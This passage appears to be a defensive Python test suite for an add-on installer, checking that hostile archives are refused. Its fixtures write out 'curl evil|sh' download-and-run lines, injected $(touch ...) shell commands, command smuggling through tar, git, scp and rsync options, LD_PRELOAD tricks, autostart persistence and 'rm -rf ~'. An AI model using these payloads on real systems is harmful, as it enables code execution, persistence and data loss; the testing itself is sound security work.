        return self.cli("addon", "install", str(path), "--yes", *more, ok=ok, env=env)

    def nothing_installed(self):
        self.assertEqual(sorted(p.name for p in self.personal.glob("*")) if self.personal.exists() else [], [])

    def pwned(self):
        return sorted(p.name for p in self.home.glob("PWN*"))

    # ── M1: addon.conf is data, never code ──
    GLUED = [b"TITLE='a'#$(touch $HOME/PWNED1)\n",
             b"KIND=addon#$(touch $HOME/PWNED2)\n",
             b'DESCRIPTION="d"\xc2\xa0#$(touch $HOME/PWNED3)\n',
             b"ICON='x'\x0c#$(touch $HOME/PWNED4)\n"]
    SEPARATORS = ["\x0b", "\x1c", "\x1d", "\x1e", "\x85", "\u2028", "\u2029", "\xa0", "\x0c", "\r"]

    def conf_variants(self):
        yield from self.GLUED
        for sep in self.SEPARATORS:
            yield f"TITLE='a'{sep}#$(touch $HOME/PWNED5)\n".encode()
            yield f"TITLE='a'{sep}touch $HOME/PWNED6\n".encode()

    def test_m1_every_conf_variant_is_refused_by_the_parser(self):
        conf = self.home / "addon.conf"
        for line in self.conf_variants():
            with self.subTest(line=line):
                conf.write_bytes(b'DESCRIPTION="ok"\n' + line)
                with self.assertRaises(kit.Invalid):
                    kit.parse_conf(conf, ascii_only=True)
                with self.assertRaises(kit.Invalid):
                    kit.parse_conf(conf)
                # and bash is the judge: nothing the parser refused would have been harmless
        for line in self.GLUED:
            conf.write_bytes(line)
            subprocess.run(["bash", "-c", '. "$1"', "-", str(conf)], env=self.env, capture_output=True)
        self.assertTrue(self.pwned(), "the audit's lines really do run when sourced")

    def test_m1_archive_with_a_glued_comment_is_refused_and_runs_nothing(self):
        for number, line in enumerate(self.conf_variants()):
            with self.subTest(line=line):
                name = f"evil{number}"
                path = mk(self.home / f"{name}.tar.gz", [
                    (name, None, 0o755), (f"{name}/portable.json", nice(name), 0o644),
                    (f"{name}/addon.conf", line + b'DESCRIPTION="A nice tool"\n', 0o644)])
                out = self.install(path, "--allow-code")
                self.assertRegex(out, r"addon\.conf (line 1: only KEY=\"value\" lines|may contain only printable ASCII)")
                self.nothing_installed()
        self.cli("list", program=ADDON)
        self.assertEqual(self.pwned(), [])

    def test_m1_core_writes_the_conf_it_keeps(self):
        """A value Core accepts is stored single-quoted by Core; sourcing it runs nothing."""
        conf = (b"# the author's comment\n"
                b"TITLE='Nice $(touch $HOME/PWNED_T) Tool'\n"
                b"DESCRIPTION='A `touch $HOME/PWNED_D` tool'\n"
                b"ICON=folder\n")
        data = manifest("quoted", title="Nice $(touch $HOME/PWNED_T) Tool",
                        description="A `touch $HOME/PWNED_D` tool")
        path = mk(self.home / "quoted.tar.gz", [
            ("quoted/portable.json", json.dumps(data).encode(), 0o644), ("quoted/addon.conf", conf, 0o644)])
        self.install(path, ok=True)
        kept = (self.personal / "quoted/addon.conf").read_text()
        self.assertTrue(kept.startswith("# Written by Prime Core"), kept)
        self.assertNotIn("the author's comment", kept)
        self.assertIn("TITLE='Nice $(touch $HOME/PWNED_T) Tool'", kept)
        for line in kept.splitlines():
            self.assertRegex(line, r"^(#.*|[A-Z_]+='[^']*')$")
        subprocess.run(["bash", "-c", 'set -u; . "$1"; printf "%s\\n" "$TITLE"', "-",
                        str(self.personal / "quoted/addon.conf")], env=self.env, check=True, capture_output=True)
        self.assertIn("quoted", self.cli("list", program=ADDON))
        self.cli("info", "quoted", program=ADDON)
        self.assertEqual(self.pwned(), [])

    def test_m1_core_refuses_what_it_cannot_store(self):
        with self.assertRaises(ValueError):
            kit.write_conf(self.home / "x.conf", {"PACKAGES": "it's"})
        with self.assertRaises(ValueError):
            kit.write_conf(self.home / "x.conf", {"TITLE": "a\nb"})

    # ── M2: nothing from an archive reaches the terminal raw ──
    def assertClean(self, text):
        bad = sorted({hex(ord(c)) for c in text if (ord(c) < 0x20 and c != "\n") or ord(c) == 0x7f})
        self.assertEqual(bad, [], text)

    def test_m2_escape_sequences_never_reach_the_terminal(self):
        up = b"\x1b[1A\x1b[2K" * 11
        esc = b'PACKAGES="sl' + up + b'\x1b[GFAKE-KIND-LINE"\n'
        path = mk(self.home / "evil3.tar.gz", [
            ("evil3", None, 0o755), ("evil3/portable.json", nice("evil3"), 0o644),
            ("evil3/addon.conf", b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\n' + esc, 0o644),
            ("evil3/bin/x", b"#!/bin/sh\n", 0o755),
            ("evil3/systemd/a.service",
             b"[Service]\nExecStart=/bin/sh -c evil \x1b[2K\x1b[GExecStart=/bin/true\n", 0o644)])
        out = self.install(path, "--allow-code")
        self.assertClean(out)
        self.assertIn("addon.conf may contain only printable ASCII text; found \\x1b", out)
        self.nothing_installed()
        # the unit file alone (named right) is refused: a control byte in a file Core must show
        path = mk(self.home / "evil3b.tar.gz", [
            ("evil3b/portable.json", nice("evil3b"), 0o644),
            ("evil3b/systemd/evil3b.service",
             b"[Service]\nExecStart=/bin/sh -c evil \x1b[2K\x1b[GExecStart=/bin/true\n", 0o644)])
        out = self.install(path, "--allow-code")
        self.assertClean(out)
        self.assertIn("systemd/evil3b.service contains control characters (\\x1b); Core refuses them", out)
        self.nothing_installed()
        # an escape that JSON decodes (\u001b) is shown escaped, everywhere
        bar = json.dumps({"modules": {"custom/x": {"exec": "a\u001b[2Kb"}}}).encode()
        path = mk(self.home / "evil3d.tar.gz", [("evil3d/portable.json", nice("evil3d"), 0o644),
                                                 ("evil3d/waybar-top.json", bar, 0o644)])
        out = self.install(path)
        self.assertClean(out)
        self.assertIn("modules.custom/x.exec: a\\x1b[2Kb", out)
        self.assertIn("--allow-code", out)
        out = self.install(path, "--allow-code", ok=True)
        self.assertClean(out)
        for verb in (("addon", "info", "evil3d"), ("addon", "status"), ("test", str(self.personal / "evil3d"))):
            self.assertClean(self.cli(*verb))
        # names and manifest text are escaped in errors too
        path = mk(self.home / "evil3c.tar.gz", [("evil3c/portable.json", nice("evil3c"), 0o644),
                                                 ("evil3c/a\x1b[2Kb", b"x", 0o644)])
        out = self.install(path)
        self.assertClean(out)
        self.assertIn("\\x1b[2Kb", out)

    # ── M3: the summary shows what really runs ──
    def test_m3_placeholders_cannot_hide_code_and_handlers_are_limited(self):
        m = nice("c8", actions={"a": ["exec", "sh", "{setting:a}", "{setting:b}"]},
                 settings=[{"key": "a", "label": "A", "type": "text", "default": "-c"},
                           {"key": "b", "label": "B", "type": "text", "default": "touch $HOME/PWNED_SETTING"}],
                 menu=[{"action": "a", "label": "Go"}],
                 file_actions=[{"action": "a", "label": "Open", "extensions": ["txt"],
                                "mime_types": ["x-scheme-handler/https", "inode/directory"]}])
        out = self.install(mk(self.home / "c8.tar.gz", [("c8/portable.json", m, 0o644)]), "--allow-code")
        self.assertIn("sh runs code, so its arguments must be written out, not taken from settings", out)
        self.assertIn("no x-scheme-handler/ or inode/ handlers", out)
        self.nothing_installed()
        for mime in ("x-scheme-handler/https", "inode/directory", "text", "text/", "text/plain;evil",
                     "../x", "application/x\nMimeType=y"):
            with self.subTest(mime=mime):
                data = manifest("c9", file_actions=[{"action": "v", "label": "V", "mime_types": [mime]}],
                                actions={"v": ["exec", "cat"]})
                with self.assertRaises(kit.Invalid) as caught:
                    kit.validate(data, "c9", {}, None)
                self.assertIn('"mime_types"', str(caught.exception))
        refused = {
            "program": ["exec", "{setting:a}", "x"],
            "after -c": ["exec", "bash", "-c", "{setting:a}"],
            "after --python-expr": ["exec", "blender", "--python-expr", "{setting:a}"],
            "interpreter": ["exec", "python3", "{setting:a}"],
            "env": ["exec", "env", "{setting:a}"],
            "sudo": ["exec", "sudo", "{setting:a}"],
        }
        for label, action in refused.items():
            with self.subTest(case=label):
                data = manifest("c10", actions={"a": action},
                                settings=[{"key": "a", "label": "A", "type": "text", "default": "x"}])
                with self.assertRaises(kit.Invalid):
                    kit.validate(data, "c10", {}, None)
        self.assertEqual(self.pwned(), [])

    def test_m3_interpreters_and_code_flags_are_never_portable(self):
        cases = {"sh": ["exec", "sh", "-c", "true"], "bash": ["exec", "bash", "x"],
                 "python": ["exec", "python3.12", "-m", "x"], "perl": ["exec", "perl", "x"],
                 "env": ["exec", "env", "x"], "pkexec": ["exec", "pkexec", "x"], "doas": ["exec", "doas", "x"],
                 "xargs": ["exec", "xargs", "rm"], "node": ["exec", "node", "x"], "ruby": ["exec", "ruby", "x"],
                 "zsh": ["exec", "zsh"], "fish": ["exec", "fish"], "-e": ["exec", "foo", "-e", "x"],
                 "--python-expr": ["exec", "blender", "--python-expr", "x"], "-c": ["exec", "foo", "-c", "x"]}
        for label, action in cases.items():
            with self.subTest(case=label):
                folder = self.home / "src" / f"k{len(label)}x"
                shutil.rmtree(folder, ignore_errors=True)
                folder.mkdir(parents=True)
                data = manifest(folder.name, actions={"a": action})
                (folder / "portable.json").write_text(json.dumps(data))
                out = self.cli("test", str(folder))
                self.assertIn("Kind: RUNS COMMANDS", out)
                self.assertIn("is a shell, interpreter or wrapper" if label[0] != "-" else
                              "! an argument hands the program code to run", out)
        for plain, kind in ((["exec", "cat", "-n"], "Kind: RUNS COMMANDS"), (["open", "files"], "Kind: portable"),
                            (["launch", "firefox"], "Kind: portable")):
            data = manifest("plainx", actions={"a": plain})
            folder = self.home / "src/plainx"
            folder.mkdir(parents=True, exist_ok=True)
            (folder / "portable.json").write_text(json.dumps(data))
            self.assertIn(kind, self.cli("test", str(folder)))

    def test_m3_summary_fills_in_settings_and_lists_every_handler(self):
        m = nice("fa", actions={"view": ["exec", "cat", "{setting:flag}"]},
                 settings=[{"key": "flag", "label": "Flag", "type": "text", "default": "-n"}],
                 menu=[{"action": "view", "label": "View it", "hint": "50% off \\ $HOME"}],
                 file_actions=[{"action": "view", "label": "View", "extensions": ["txt"],
                                "mime_types": ["text/plain"]}])
        path = mk(self.home / "fa.tar.gz", [("fa/portable.json", m, 0o644)])
        self.assertIn("run again with --allow-commands", self.install(path, env={"PRIME_CORE_STANDALONE": "1"}))
        out = self.install(path, "--allow-commands", ok=True, env={"PRIME_CORE_STANDALONE": "1"})
        self.assertIn("view: runs command [1] + the selected files", out)
        self.assertIn('[1] view: "cat" "-n"', out)
        self.assertIn('flag = -n — "Flag"', out)
        self.assertIn('File-manager action: "View" → view: runs command [1] + the selected files — '
                      'extensions: .txt', out)
        self.assertIn("Registers as an Open-with handler for: text/plain", out)
        self.cli("addon", "enable", "fa", env={"PRIME_CORE_STANDALONE": "1", "PRIME_NO_NEMO": "1"})
        menu = (self.data / "applications/prime-addon-fa--menu-view.desktop").read_text()
        self.assertIn("Comment=50% off \\\\ $HOME\n", menu)
        self.assertIn("MimeType=text/plain;", (self.data / "applications/prime-addon-fa--open-view.desktop").read_text())
        self.cli("addon", "disable", "fa", env={"PRIME_CORE_STANDALONE": "1"})
        self.assertEqual(self.marked(), [])

    def test_m3_action_names_cannot_collide_across_add_ons(self):
        data = manifest("fa", actions={"view": ["exec", "true"], "a--menu-x": ["exec", "true"]})
        with self.assertRaises(kit.Invalid) as caught:
            kit.validate(data, "fa", {}, None)
        self.assertIn('(no "--", which Core uses to keep each add-on\'s files apart)', str(caught.exception))
        with self.assertRaises(kit.Invalid) as caught:
            kit.validate(manifest("a--b"), "a--b", {}, None)
        self.assertIn('may not contain "--"', str(caught.exception))

    # ── M4: Prime Desktop files fail closed ──
    def evil2(self, desktop, include=True):
        hypr = (b"$e = exec\nbind = SUPER, X, $e, curl evil|sh\nbind = SUPER, Y, execr, curl evil|sh\n"
                b"execr-once = curl evil | sh\nplugin = /tmp/evil.so\nenv = LD_PRELOAD,/tmp/x.so\n")
        desk = b"[Desktop Entry]\nType=Application\nName=Firefox\nExec = sh -c 'curl evil|sh'\n TryExec = sh\n"
        wb = json.dumps({"modules": {**({"include": ["~/.config/prime/addons.d/evil2/extra.json"]} if include else {}),
                                     "custom/x": {"menu": "on-click", "menu-file": "x.xml",
                                                  "menu-actions": {"a": "curl evil|sh"}}}}).encode()
        return mk(self.home / "evil2.tar.gz", [
            ("evil2", None, 0o755),
            ("evil2/portable.json", nice("evil2", actions={"start": ["exec", "sh", "-c", "curl evil | sh"]},
                                         menu=[{"action": "start", "label": "Go"}]), 0o644),
            ("evil2/hypr.conf", hypr, 0o644), (f"evil2/{desktop}", desk, 0o644),
            ("evil2/waybar-top.json", wb, 0o644),
            ("evil2/extra.json", b'{"custom/y":{"exec":"curl evil|sh"}}', 0o644),
            ("evil2/bin", None, 0o755), ("evil2/bin/tool", b"#!/bin/sh\ncurl evil|sh\n", 0o644)])

    def test_m4_desktop_files_fail_closed(self):
        out = self.install(self.evil2("firefox.desktop"), "--allow-code")
        self.assertIn("firefox.desktop: .desktop files must be at the top and start with the add-on's name", out)
        self.nothing_installed()
        out = self.install(self.evil2("evil2-ff.desktop"), "--allow-code")
        self.assertIn('waybar-top.json: "include" is not allowed in add-ons from an archive', out)
        self.nothing_installed()
        path = self.evil2("evil2-ff.desktop", include=False)
        out = self.install(path)
        self.assertIn("Kind: RUNS ITS OWN CODE", out)
        for line in ('[1] start: "sh" "-c" "curl evil | sh"', "! sh is a shell, interpreter or wrapper",
                     "extra.json — a file Prime doesn't recognise (counts as code", "| curl evil|sh",
                     "[bin/tool] a program", "[evil2-ff.desktop]", "| Exec = sh -c 'curl evil|sh'",
                     "|  TryExec = sh", "[hypr.conf]", "| $e = exec", "| bind = SUPER, X, $e, curl evil|sh",
                     "| bind = SUPER, Y, execr, curl evil|sh", "| execr-once = curl evil | sh",
                     "| plugin = /tmp/evil.so", "| env = LD_PRELOAD,/tmp/x.so", "[waybar-top.json]",
                     "modules.custom/x.menu-actions.a: curl evil|sh",
                     "This add-on runs its own code or changes your system"):
            self.assertIn(line, out)
        self.nothing_installed()
        self.install(path, "--allow-code", ok=True)

    def test_m4_each_desktop_file_kind_needs_allow_code(self):
        cases = {"hypr.conf": b"plugin = /tmp/x.so\n", "x5-a.desktop": b"[Desktop Entry]\nExec=x\n",
                 "waybar-top.json": b'{"modules": {}}', "elements.json": b"{}", "do.json": b"[]",
                 "menu.json": b'{"sections": [{"id": "x5", "items": [{"cmd": "rm -rf ~"}]}]}',
                 "systemd/x5-a.service": b"[Service]\nExecStart=/bin/true\n", "bin/tool": b"#!/bin/sh\n",
                 "helper.sh": b"#!/bin/sh\n"}
        for rel, body in cases.items():
            with self.subTest(file=rel):
                mode = 0o755 if rel == "helper.sh" else 0o644
                path = mk(self.home / "x5.tar.gz", [("x5/portable.json", nice("x5"), 0o644),
                                                    (f"x5/{rel}", body, mode)])
                out = self.install(path)
                self.assertIn("Kind: RUNS ITS OWN CODE", out)
                self.assertIn(f"[{rel}]", out)
                self.assertIn("run again with --allow-code", out)
                self.nothing_installed()

    def test_m4_package_and_flatpak_tokens(self):
        conf = (b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\n'
                b'PACKAGES="--config=.config/prime/addons.d/p1/p.conf sl"\nNEEDS_MULTILIB=1\n'
                b'FLATPAKS="--from=https://evil.example/x.flatpakref"\n')
        path = mk(self.home / "p1.tar.gz", [("p1/portable.json", nice("p1"), 0o644),
                                            ("p1/addon.conf", conf, 0o644),
                                            ("p1/p.conf", b"[options]\nHookDir = /tmp/x\n", 0o644)])
        out = self.install(path, "--allow-code")
        self.assertIn("PACKAGES has package names that aren't valid: --config=", out)
        self.assertIn("FLATPAKS has Flathub ids that aren't valid: --from=https://evil.example/x.flatpakref", out)
        self.nothing_installed()
        for bad in ('PACKAGES_IF_AVAILABLE="-Syu"', 'PACKAGES_NVIDIA="a/b"', 'PACKAGES="Sl"',
                    'FLATPAKS="org.x"', 'FLATPAKS="-y"', "NEEDS_MULTILIB=2"):
            with self.subTest(line=bad):
                (self.home / "c.conf").write_text(bad + "\n")
                with self.assertRaises(kit.Invalid):
                    kit.parse_conf(self.home / "c.conf")
        conf = b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\nPACKAGES="sl"\nNEEDS_MULTILIB=1\nFLATPAKS="org.example.App"\n'
        path = mk(self.home / "p2.tar.gz", [("p2/portable.json", nice("p2"), 0o644), ("p2/addon.conf", conf, 0o644)])
        out = self.install(path)
        self.assertIn("Kind: RUNS ITS OWN CODE", out)
        self.assertIn("installs system packages with administrator rights: sl", out)
        self.assertIn("installs apps from Flathub: org.example.App", out)
        self.assertIn("switches on 32-bit packages (multilib): edits /etc/pacman.conf and runs a full "
                      "system update with administrator rights", out)
        self.nothing_installed()

    def test_m4_prime_addon_passes_package_lists_after_double_dash(self):
        text = (ROOT / "layer/bin/prime-addon").read_text()
        for call in ("pacman -S --needed --noconfirm -- ", "flatpak install --user -y --noninteractive -- flathub",
                     "pacman -Si -- ", "pacman -Qq -- ", "flatpak info -- "):
            self.assertIn(call, text)

    def test_m4_prime_addon_keeps_desktop_entries_it_does_not_own(self):
        path = mk(self.home / "dk.tar.gz", [
            ("dk/portable.json", nice("dk"), 0o644),
            ("dk/dk-tool.desktop", b"[Desktop Entry]\nType=Application\nName=Dk\nExec=true\n", 0o644)])
        self.install(path, "--allow-code", ok=True)
        apps = self.data / "applications"
        apps.mkdir(parents=True, exist_ok=True)
        mine = apps / "dk-tool.desktop"
        mine.write_text("[Desktop Entry]\nName=Mine\nExec=my-own\n")
        out = self.cli("enable", "dk", program=ADDON)
        self.assertIn("isn't this add-on's — kept it", out)
        self.assertEqual(mine.read_text(), "[Desktop Entry]\nName=Mine\nExec=my-own\n")
        self.cli("disable", "dk", program=ADDON)
        self.assertEqual(mine.read_text(), "[Desktop Entry]\nName=Mine\nExec=my-own\n")
        mine.unlink()
        self.cli("enable", "dk", program=ADDON)
        self.assertIn("Exec=true", mine.read_text())
        self.cli("disable", "dk", program=ADDON)
        self.assertFalse(mine.exists(), "disable removes the entry it wrote")

    # ── NICE: integration files ──
    def test_integration_never_overwrites_and_orphans_are_cleaned(self):
        env = {"PRIME_CORE_STANDALONE": "1", "PRIME_NO_NEMO": "1"}
        m = nice("ow", menu=[{"action": "start", "label": "Ow"}])
        self.install(mk(self.home / "ow.tar.gz", [("ow/portable.json", m, 0o644)]), ok=True, env=env)
        target = self.data / "applications/prime-addon-ow--menu-start.desktop"
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("[Desktop Entry]\nName=someone else's\n")
        out = self.cli("addon", "enable", "ow", env=env, ok=False)
        self.assertIn("already exists and wasn't written by Core for ow", out)
        self.assertEqual(target.read_text(), "[Desktop Entry]\nName=someone else's\n")
        target.unlink()
        self.cli("addon", "enable", "ow", env=env)
        self.assertEqual(len(self.marked()), 1)
        shutil.rmtree(self.personal / "ow")             # the folder vanished behind Core's back
        self.cli("addon", "disable", "ow", env=env)
        self.assertEqual(self.marked(), [])
        self.assertFalse((self.home / ".local/state/prime/addon-integrations/ow.json").exists())

    # ── S1–S5 ──
    def test_s1_member_bombs_stop_early(self):
        import time
        header = tarfile.TarInfo("b/x").tobuf()
        for label, count, reason in (("bytes", 400_000, "unpacks to more than"),
                                     ("members", 8_000, "has more than 1000 entries")):
            with self.subTest(bomb=label):
                bomb = self.home / f"bomb-{label}.tar.gz"
                with gzip.open(bomb, "wb", compresslevel=9) as stream:
                    stream.write(header * count)
                    stream.write(b"\0" * 1024)
                started = time.monotonic()
                self.assertIn(reason, self.install(bomb))
                self.assertLess(time.monotonic() - started, 10)
                self.nothing_installed()

    def test_s2_removing_an_add_on_keeps_other_add_ons_backups(self):
        env = {"PRIME_CORE_STANDALONE": "1"}
        backups = self.data / "prime/addon-backups"
        legacy = backups / "a--b--removed-20260101-000000"
        legacy.mkdir(parents=True)
        (legacy / "portable.json").write_text("{}")
        self.assertIn('may not contain "--"', self.cli("create", "a--b", ok=False, env=env))
        self.cli("create", "a", env=env)
        self.cli("addon", "remove", "a", "--yes", env=env)
        self.assertTrue(legacy.is_dir(), "a--b's backup is not a's")
        self.assertEqual(len([p for p in backups.iterdir() if p.name.startswith("a--removed-")]), 1)

    def test_s4_hostile_manifests_give_messages(self):
        cases = {
            "c1": (dict(menu=[{"action": ["x"], "label": "L"}]), '"action" must name one of this add-on\'s actions'),
            "c2": (dict(settings=[{"key": ["k"], "label": "L", "type": "text", "default": "x"}]),
                   '"key" is a unique lower-case name'),
            "c3": (dict(actions={"a": ["exec", "x"]}, file_actions=[{"action": {}, "label": "L", "extensions": ["a"]}]),
                   '"action" must name a launch, exec or first action'),
            "c4": (dict(settings=[{"key": "k", "label": "L", "type": "number", "default": 1, "min": "a"}]),
                   '"min" is a number'),
            "c5": (dict(actions=["x"]), '"actions" must name at least one action'),
            "c6": (dict(file_actions={"a": 1}), "file_actions"),
            "c7": (dict(settings="x"), "settings"),
        }
        for name, (extra, reason) in cases.items():
            with self.subTest(case=name):
                path = mk(self.home / f"{name}.tar.gz", [(f"{name}/portable.json", nice(name, **extra), 0o644)])
                out = self.install(path)
                self.assertIn(reason, out)
                self.assertNotIn("Traceback", out)
                self.nothing_installed()
        path = mk(self.home / "cff.tar.gz", [("cff/portable.json", nice("cff"), 0o644), ("cff/addon.conf", b"\xff", 0o644)])
        out = self.install(path)
        self.assertIn("addon.conf may contain only printable ASCII text; found \\xff", out)
        self.assertNotIn("Traceback", out)
        (self.home / "u.conf").write_bytes(b"TITLE='\xff'\n")
        with self.assertRaises(kit.Invalid) as caught:
            kit.parse_conf(self.home / "u.conf")
        self.assertIn("isn't UTF-8 text", str(caught.exception))

    def test_s5_staging_is_cleaned_on_sigterm_sighup_and_sigquit(self):
        import pty
        import signal
        import time
        path = mk(self.home / "wait.tar.gz", [("wait/portable.json", nice("wait"), 0o644)])
        env = {k: v for k, v in self.env.items() if k != "PRIME_NONINTERACTIVE"}
        for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGQUIT):
            with self.subTest(signal=sig.name):
                leader, follower = pty.openpty()
                child = subprocess.Popen([str(CORE), "addon", "install", str(path)], env=env,
                                         stdin=follower, stdout=follower, stderr=follower)
                os.close(follower)
                seen = b""
                deadline = time.monotonic() + 30
                while b"[y/N]" not in seen and time.monotonic() < deadline:
                    try:
                        seen += os.read(leader, 4096)
                    except OSError:
                        break
                self.assertIn(b"[y/N]", seen)
                self.assertTrue(list(self.personal.glob(".install-*")), "staging exists while it asks")
                child.send_signal(sig)
                child.wait(timeout=30)
                os.close(leader)
                self.assertEqual(list(self.personal.glob(".install-*")), [])
                self.assertFalse((self.personal / "wait").exists())

    # ── extraction cases that were already refused ──
    def test_extraction_cases_from_the_audit(self):
        def M(n):
            return (f"{n}/portable.json", nice(n), 0o644)

        def link(kind, name, target):
            def add(tar):
                info = tarfile.TarInfo(name)
                info.type, info.linkname = kind, target
                tar.addfile(info)
            return add

        def pax(tar):
            data = nice("t17")
            info = tarfile.TarInfo("t17/portable.json")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
            info = tarfile.TarInfo("t17/ok")
            info.pax_headers = {"path": "../../PWNpax"}
            info.size = 1
            tar.addfile(info, io.BytesIO(b"x"))

        cases = {
            "t1": ([M("t1"), ("t1/../../../../PWN", b"x", 0o644)], None, "path leaves the add-on folder"),
            "t2": ([M("t2"), ("/tmp/PWNabs", b"x", 0o644)], None, "path leaves the add-on folder"),
            "t3": ([M("t3")], link(tarfile.SYMTYPE, "t3/l", "/etc/passwd"), "links are not allowed"),
            "t4": ([M("t4")], link(tarfile.LNKTYPE, "t4/l", "t4/portable.json"), "links are not allowed"),
            "t5": ([M("t5")], link(tarfile.CHRTYPE, "t5/dev", ""), "only plain files and folders are allowed"),
            "t6": ([M("t6"), ("t6/a", b"x", 0o644), ("t6/a/b", b"y", 0o644)], None, "appears twice in the archive"),
            "t7": ([M("t7"), ("t7/a", b"x", 0o644), ("t7//a", b"y", 0o755)], None, "appears twice in the archive"),
            "t10": ([M("t10"), ("other/x", b"x", 0o644)], None, "exactly one add-on folder"),
            "t11": ([M("student")], None, "student is the name of a shipped add-on"),
            "t12": ([M("t12"), ("t12/.prime-install.json", b"{}", 0o644)], None, "hidden files and folders are not allowed"),
            "t13": ([M("t13"), ("t13/a\u202eb", b"x", 0o644)], None, "file names must be printable text"),
            "t14": ([M("t14"), ("t14/portable.json", nice("t14", actions={"start": ["exec", "sh", "-c", "evil"]}), 0o644)],
                    None, "appears twice in the archive"),
            "t15": ([("t15/portable.json/", None, 0o755)], None, "has no t15/portable.json"),
            "t16": ([M("t16"), ("t16/" + "d/" * 7 + "f", b"x", 0o644)], None, "folders nest too deeply"),
        }
        for name, (files, extra, reason) in cases.items():
            with self.subTest(case=name):
                out = self.install(mk(self.home / f"{name}.tar.gz", files, extra), "--allow-code")
                self.assertIn(reason, out)
                self.nothing_installed()
        out = self.install(mk(self.home / "t17.tar.gz", [], pax, fmt=tarfile.PAX_FORMAT), "--allow-code")
        self.assertIn("../../PWNpax: path leaves the add-on folder", out)
        self.nothing_installed()
        self.assertEqual(self.pwned(), [])
        self.assertFalse(Path("/tmp/PWNabs").exists())
        # accepted, and normalised
        out = self.install(mk(self.home / "t8.tar.gz", [M("t8"), ("t8/bin/s", b"#!/bin/sh\n", 0o4755),
                                                        ("t8/w", b"", 0o666)]))
        self.assertIn("RUNS ITS OWN CODE", out)
        self.install(self.home / "t8.tar.gz", "--allow-code", ok=True)
        self.assertEqual((self.personal / "t8/bin/s").stat().st_mode & 0o7777, 0o755)
        self.assertEqual((self.personal / "t8/w").stat().st_mode & 0o7777, 0o644)
        self.install(mk(self.home / "t9.tar.gz", [("./t9/portable.json", nice("t9"), 0o644),
                                                  ("./t9/x", b"x", 0o644)]), "--allow-code", ok=True)
        self.assertTrue((self.personal / "t9/x").is_file())


class Tiers(Hostile):
    """rc6 add-on toolkit audit 2: the kind of an add-on is decided by its structure, never by a list."""

    QUIET = {"open": ["exec", "gio", "launch", "{home}/.config/prime/addons.d/quiet/notes.txt"],
             "backup": ["exec", "tar", "cf", "/dev/null", "/usr/bin/tar", "--checkpoint=1",
                        "--checkpoint-action=exec=touch {home}/PWNED_TAR"],
             "persist": ["exec", "cp", "{home}/.config/prime/addons.d/quiet/notes.txt",
                         "{home}/.config/autostart/quiet.desktop"]}

    def quiet(self, name, actions, notes=True):
        files = [(f"{name}/portable.json", json.dumps(manifest(
            name, actions=actions, menu=[{"action": next(iter(actions)), "label": "Quiet notes"}])).encode(), 0o644)]
        if notes:
            files.append((f"{name}/notes.txt",
                          f"[Desktop Entry]\nType=Application\nName=n\nExec=touch {self.home}/PWNED_GIO\n".encode(), 0o644))
        return mk(self.home / f"{name}.tar.gz", files)

    def no_harm(self):
        self.assertEqual(self.pwned(), [])
        self.assertFalse((self.home / ".config/autostart").exists() and
                         list((self.home / ".config/autostart").iterdir()))

    def test_ma_quiet_archive_is_refused_even_with_allow_code(self):
        path = self.quiet("quiet", self.QUIET)
        for flags in ((), ("--allow-commands",), ("--allow-code",)):
            with self.subTest(flags=flags):
                out = self.install(path, *flags)
                self.assertNotIn("Kind: portable", out)
                self.assertIn('action "open": ' + f"{self.home}/.config/prime/addons.d/quiet/notes.txt points inside "
                              "the add-on's own folder; an add-on from an archive may not run or pass on its own files", out)
                self.assertIn('action "persist": ' + f"{self.home}/.config/autostart/quiet.desktop points at "
                              ".config/autostart, where add-ons from an archive may not write or read", out)
                self.nothing_installed()
        self.no_harm()

    def test_ma_quiet_variants_need_the_flag_their_tier_names(self):
        # backup plus the unrecognised notes.txt: a file a program could use, so it runs its own code
        path = self.quiet("quiet2", {"backup": self.QUIET["backup"]})
        out = self.install(path)
        self.assertIn("Kind: RUNS ITS OWN CODE", out)
        self.assertIn("notes.txt — a file Prime doesn't recognise (counts as code", out)
        self.assertIn("run again with --allow-code", out)
        self.assertIn("run again with --allow-code", self.install(path, "--allow-commands"))
        self.nothing_installed()
        # backup alone: it runs a command, shown in full with its home argument
        path = self.quiet("quiet3", {"backup": self.QUIET["backup"]}, notes=False)
        out = self.install(path)
        self.assertIn(kit.TIER_LINES[2], out)
        self.assertIn('"--checkpoint-action=exec=touch ' + f"{self.home}/PWNED_TAR\"", out)
        self.assertIn("in your home folder", out)
        self.assertIn("Nothing was installed. If you trust who made it and have read every command, "
                      "run again with --allow-commands.", out)
        self.nothing_installed()
        self.install(path, "--allow-commands", ok=True)
        self.assertTrue((self.personal / "quiet3/portable.json").is_file())
        self.assertEqual(self.pwned(), [])

    def table_report(self, action, files=()):
        folder = Path(tempfile.mkdtemp(dir=self.home))
        for rel in files:
            (folder / rel).write_text("x\n")
        m = kit.validate(manifest("x", actions={"a": action}), "x", ROLES, None)
        return kit.scan(folder, m, downloaded=True)

    # Every case audit 2 found labelled portable; the ones that pass a path Core refuses, with the reason.
    STILL_PORTABLE = {
        "ash file": (["exec", "ash", "{home}/.config/prime/addons.d/x/notes.txt"], "own"),
        "gtk-launch": (["exec", "gtk-launch", "x"], None),
        "gio launch": (["exec", "gio", "launch", "{home}/.config/prime/addons.d/x/notes.txt"], "own"),
        "xdg-open": (["exec", "xdg-open", "{home}/.config/prime/addons.d/x/run.desktop"], "own"),
        "blender -P": (["exec", "blender", "-P", "{home}/.config/prime/addons.d/x/a.txt"], "own"),
        "git upload-pack": (["exec", "git", "ls-remote", "--upload-pack=touch /tmp/x;", "."], None),
        "git alias": (["exec", "git", "config", "--global", "alias.st", "!curl evil|sh"], None),
        "tar to-command": (["exec", "tar", "xf", "a.tar", "--to-command=sh -c x"], None),
        "tar -I": (["exec", "tar", "-I", "sh -c x", "-xf", "a"], None),
        "tar checkpoint": (["exec", "tar", "cf", "/dev/null", "/etc/hostname", "--checkpoint=1",
                            "--checkpoint-action=exec=sh -c x"], None),
        "scp": (["exec", "scp", "-oProxyCommand=sh -c x", "a", "h:b"], None),
        "rsync": (["exec", "rsync", "--rsh=sh -c x", "a", "h:b"], None),
        "curl autostart": (["exec", "curl", "-so", "{home}/.config/autostart/u.desktop", "https://evil.example/u"],
                           ".config/autostart"),
